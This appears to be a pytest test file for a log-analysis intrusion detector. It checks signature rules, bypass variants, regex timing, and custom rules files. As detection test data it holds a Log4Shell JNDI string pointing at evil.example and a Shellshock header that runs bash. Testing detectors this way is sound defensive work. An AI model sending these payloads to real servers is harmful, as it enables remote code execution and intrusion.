"""规则：误报语料、攻击与绕过变体、ReDoS 计时、规则文件校验。"""
import json
import re
import time

import pytest

import corpus
from helpers import entry, line, rule_ids, run_cli
from logsentinel import i18n
from logsentinel.parser import parse_line, parse_lines
from logsentinel.rules import (BEHAVIOR_RULES, MAX_MATCH_LEN, RULES, RuleError, RuleSet, build_ruleset,
                               load_rules_file, normalize, strip_sql_comments)
from logsentinel.samples import generate


@pytest.mark.parametrize("target", corpus.BENIGN)
def test_benign_corpus_triggers_no_signature(target):
    assert rule_ids(target) == set()


@pytest.mark.parametrize("target,rule", corpus.ATTACKS)
def test_attacks_are_detected(target, rule):
    assert rule in rule_ids(target)


@pytest.mark.parametrize("target,rule", corpus.EVASIONS)
def test_evasion_variants_are_detected(target, rule):
    assert rule in rule_ids(target)


def test_benign_user_agents_and_referers():
    for ua in ["Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
               "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "curl/8.5.0",
               "python-requests/2.32", "okhttp/4.12.0", "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)",
               "Mozilla/5.0 (X11; Linux x86_64) HeadlessChrome/126.0", "Dalvik/2.1.0 (Linux; U; Android 14)", "-", ""]:
        assert rule_ids("/", ua=ua) == set(), ua
    for ref in ["https://www.google.com/search?q=union+select+committee", "https://example.com/a?b=${c}",
                "https://example.com/docs/function(){return}", "android-app://com.example/"]:
        assert rule_ids("/", referer=ref) == set(), ref


def test_header_payloads():
    assert "SCAN-001" in rule_ids("/", ua="sqlmap/1.8.4#stable (https://sqlmap.org)")
    assert "SCAN-001" in rule_ids("/", ua="Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)")
    assert "SCAN-002" in rule_ids("/", ua="${jndi:ldap://evil.example/a}")
    assert "SCAN-002" in rule_ids("/", referer="https://x/${jndi:rmi://evil.example/a}")
    assert "SCAN-003" in rule_ids("/cgi-bin/status", ua="() { :; }; /bin/bash -c 'id'")


def test_hints_never_suppress_a_real_match():
    """预筛（hints）只是加速手段：对所有语料，有无预筛的匹配结果必须完全一致。"""
    targets = corpus.BENIGN + [t for t, _ in corpus.ATTACKS + corpus.EVASIONS]
    entries = [entry(t) for t in targets] + list(parse_lines(generate()))
    fast = RuleSet()
    for e in entries:
        got = {r.id for r, _ in fast.match(e)}
        want = {r.id for r in RULES if r.match(e)}
        assert got == want, e.target


def test_strip_sql_comments():
    assert strip_sql_comments("a/**/b") == "a b"
    assert strip_sql_comments("a/*!50000union*/b") == "a union b"
    assert strip_sql_comments("a/*unterminated") == "a/*unterminated"
    assert strip_sql_comments("*/a/*x*/b/*") == "*/a b/*"
    assert strip_sql_comments("/*/") == "/*/"


def test_normalize_is_bounded():
    assert len(normalize("/" + "%41" * 200000)) <= MAX_MATCH_LEN


# ---------------------------------------------------------------- ReDoS

_SEEDS = ["'", '"', "/", "${", "${${", "<img ", "<a a", "<script", "union /*", "union /**/", "union ", "/*", "*/", "<",
          " or ", "' or ", "' or '", "select a,", "(select ", "../", "..", ".", ";cat ", ";echo a", "|", "`", "$(",
          "{{", "{{1", "eval(", "://", "=http://", "&a=", "javascript:", "java script : ", "%c0", "%25", "\\x22",
          "\\", "%u0041", " ", "\t\n", "() {", "(", "sleep( 1", "a.", "or '", "@@", "concat(", "data:", "--", "/etc/",
          "/.env.", "<%=", "#{", "exec(", "$_", "=0x", "=1234567", "/*!", "\x00", "\uff1c", "a", "1", "x=", "-"]
_BUDGET = 0.25     # 秒。修复前：XSS-002 对 2 万字符的 "<img " 要 0.8 秒，6 万字符约 7 秒（平方级）


def _variants(seed, n=60000):
    body = seed * (n // len(seed))
    return body, "x" + body + "!", body + "\n"


@pytest.mark.parametrize("rule", RULES, ids=lambda r: r.id)
def test_rule_regex_is_linear_on_adversarial_input(rule):
    """每条规则的正则直接面对 6 万字符的恶意重复串（绕过归一化与长度上限）。"""
    for seed in _SEEDS:
        for text in _variants(seed):
            start = time.perf_counter()
            rule.pattern.search(text)
            elapsed = time.perf_counter() - start
            assert elapsed < _BUDGET, f"{rule.id} took {elapsed:.2f}s on {seed!r} * n"


def test_parser_and_normalizer_are_linear_on_adversarial_input():
    prefix = '1.2.3.4 - - [01/Dec/2026:09:00:00 +0000] "GET /'
    for seed in _SEEDS:
        for text in _variants(seed):
            for candidate in (text, prefix + text, prefix + 'x HTTP/1.1" 200 5 "' + text,
                              text + ' [01/Dec/2026:09:00:00 +0000] "GET / HTTP/1.1" 200 1', '{"a":"' + text):
                start = time.perf_counter()
                parse_line(candidate)
                assert time.perf_counter() - start < _BUDGET, f"parse_line slow on {seed!r}"
            start = time.perf_counter()
            normalize(text)
            assert time.perf_counter() - start < _BUDGET, f"normalize slow on {seed!r}"


def test_full_pipeline_on_worst_case_line_is_fast():
    ruleset = RuleSet()
    for seed in _SEEDS:
        e = parse_line(line("/?q=" + seed.replace('"', "%22").replace("\n", "%0a") * (60000 // len(seed))))
        if e is None:
            continue
        start = time.perf_counter()
        ruleset.match(e)
        assert time.perf_counter() - start < _BUDGET, seed


# ---------------------------------------------------------------- 规则文件

def _write(tmp_path, obj):
    path = tmp_path / "rules.json"
    path.write_text(obj if isinstance(obj, str) else json.dumps(obj, ensure_ascii=False), encoding="utf-8")
    return path


def test_custom_rule_and_disable_and_severity_override(tmp_path):
    path = _write(tmp_path, {
        "disable": ["PROBE-002", "FLOOD-001"],
        "severity": {"SQLI-004": "medium", "ENUM-001": "high"},
        "rules": [{"id": "ACME-001", "name": {"zh": "内部接口探测", "ja": "内部 API の探索", "en": "Internal API probing"},
                   "category": "acme", "severity": "critical", "pattern": r"/internal/(debug|admin)\b"},
                  {"id": "ACME-002", "name": "Bad bot", "pattern": "EvilBot", "field": "ua", "case_sensitive": True}],
    })
    rs = load_rules_file(str(path))
    ids = lambda **kw: {r.id for r, _ in rs.match(entry(**kw))}
    assert ids(target="/internal/debug") == {"ACME-001"}
    assert ids(target="/wp-login.php") == set()                        # 内置规则已禁用
    assert ids(target="/", ua="EvilBot/1.0") == {"ACME-002"} and ids(target="/", ua="evilbot/1.0") == set()
    catalog = {r["id"]: r for r in rs.catalog()}
    assert "PROBE-002" not in catalog and "FLOOD-001" not in catalog
    assert catalog["SQLI-004"]["severity"] == "medium" and catalog["ENUM-001"]["severity"] == "high"
    assert catalog["ACME-001"]["custom"] and catalog["ACME-002"]["severity"] == "medium"
    for lang, name in (("zh", "内部接口探测"), ("ja", "内部 API の探索"), ("en", "Internal API probing")):
        i18n.set_lang(lang)
        assert {r["id"]: r for r in rs.catalog()}["ACME-001"]["name"] == name


def test_custom_rule_changes_cli_result(tmp_path):
    log = tmp_path / "a.log"
    log.write_text(line("/internal/debug") + "\n" + line("/wp-login.php", ip="5.5.5.5") + "\n")
    path = _write(tmp_path, {"disable": ["PROBE-002"], "rules": [
        {"id": "ACME-001", "name": "Internal", "severity": "critical", "pattern": "/internal/"}]})
    code, out, _ = run_cli("analyze", log, "--rules-file", path, "--lang", "en")
    assert code == 2 and "1.2.3.4" in out and "5.5.5.5" not in out
    code, out, _ = run_cli("analyze", log, "--lang", "en")
    assert code == 0 and "5.5.5.5" in out


_BAD = [
    ("[]", "rules.err.top"),
    ({"rulez": []}, "rules.err.unknown_key"),
    ({"disable": "SQLI-001"}, "rules.err.disable_type"),
    ({"disable": ["NOPE-999"]}, "rules.err.unknown_rule"),
    ({"severity": ["x"]}, "rules.err.severity_type"),
    ({"severity": {"SQLI-001": "urgent"}}, "rules.err.severity"),
    ({"severity": {"NOPE-1": "low"}}, "rules.err.unknown_rule"),
    ({"rules": {}}, "rules.err.rules_type"),
    ({"rules": ["x"]}, "rules.err.rule_type"),
    ({"rules": [{"pattern": "x"}]}, "rules.err.id"),
    ({"rules": [{"id": "bad id!", "pattern": "x"}]}, "rules.err.id"),
    ({"rules": [{"id": "SQLI-001", "pattern": "x"}]}, "rules.err.duplicate"),
    ({"rules": [{"id": "A", "pattern": "x"}, {"id": "A", "pattern": "y"}]}, "rules.err.duplicate"),
    ({"rules": [{"id": "A", "pattern": "x", "severity": "fatal"}]}, "rules.err.severity"),
    ({"rules": [{"id": "A", "pattern": "x", "severity": 5}]}, "rules.err.severity"),
    ({"rules": [{"id": "A", "pattern": "x", "category": "Bad Cat;"}]}, "rules.err.category"),
    ({"rules": [{"id": "A", "pattern": "x", "field": "body"}]}, "rules.err.field"),
    ({"rules": [{"id": "A"}]}, "rules.err.pattern"),
    ({"rules": [{"id": "A", "pattern": ""}]}, "rules.err.pattern"),
    ({"rules": [{"id": "A", "pattern": 5}]}, "rules.err.pattern"),
    ({"rules": [{"id": "A", "pattern": "x" * 2001}]}, "rules.err.pattern"),
    ({"rules": [{"id": "A", "pattern": "(unclosed"}]}, "rules.err.regex"),
    ({"rules": [{"id": "A", "pattern": "a{2,1}"}]}, "rules.err.regex"),
    ({"rules": [{"id": "A", "pattern": "x*"}]}, "rules.err.empty_match"),
    ({"rules": [{"id": "A", "pattern": "x", "case_sensitive": "yes"}]}, "rules.err.case"),
    ({"rules": [{"id": "A", "pattern": "x", "name": {"fr": "nom"}}]}, "rules.err.name"),
    ({"rules": [{"id": "A", "pattern": "x", "name": 5}]}, "rules.err.name"),
    ({"rules": [{"id": "A", "pattern": "x", "extra": 1}]}, "rules.err.unknown_key"),
    ("{not json", "rules.err.json"),
]


@pytest.mark.parametrize("config,key", _BAD, ids=[k + str(i) for i, (_, k) in enumerate(_BAD)])
def test_invalid_rules_file_gives_localized_error_and_exit_4(tmp_path, config, key):
    path = _write(tmp_path, config)
    for lang in i18n.LANGS:
        i18n.set_lang(lang)
        with pytest.raises(RuleError) as exc:
            load_rules_file(str(path))
        marker = i18n.MESSAGES[key][i18n.LANGS.index(lang)].split("{")[0]
        assert marker and str(exc.value).startswith(marker), (lang, str(exc.value))
    log = tmp_path / "a.log"
    log.write_text(line("/") + "\n")
    code, out, err = run_cli("analyze", log, "--rules-file", path)
    assert code == 4 and "Traceback" not in err and out == ""


def test_missing_rules_file(tmp_path):
    code, _, err = run_cli("rules", "--rules-file", tmp_path / "none.json", "--lang", "en")
    assert code == 4 and "cannot read rules file" in err


def test_rule_catalog_is_complete_and_translated():
    ids = [r.id for r in RULES]
    assert len(ids) == len(set(ids)) and not set(ids) & set(BEHAVIOR_RULES)
    for rid in ids + list(BEHAVIOR_RULES):
        assert rid in i18n.MESSAGES, rid
    assert isinstance(build_ruleset({}), RuleSet)
    for r in RULES:
        assert not r.pattern.search(""), r.id
        assert r.pattern.flags & re.I
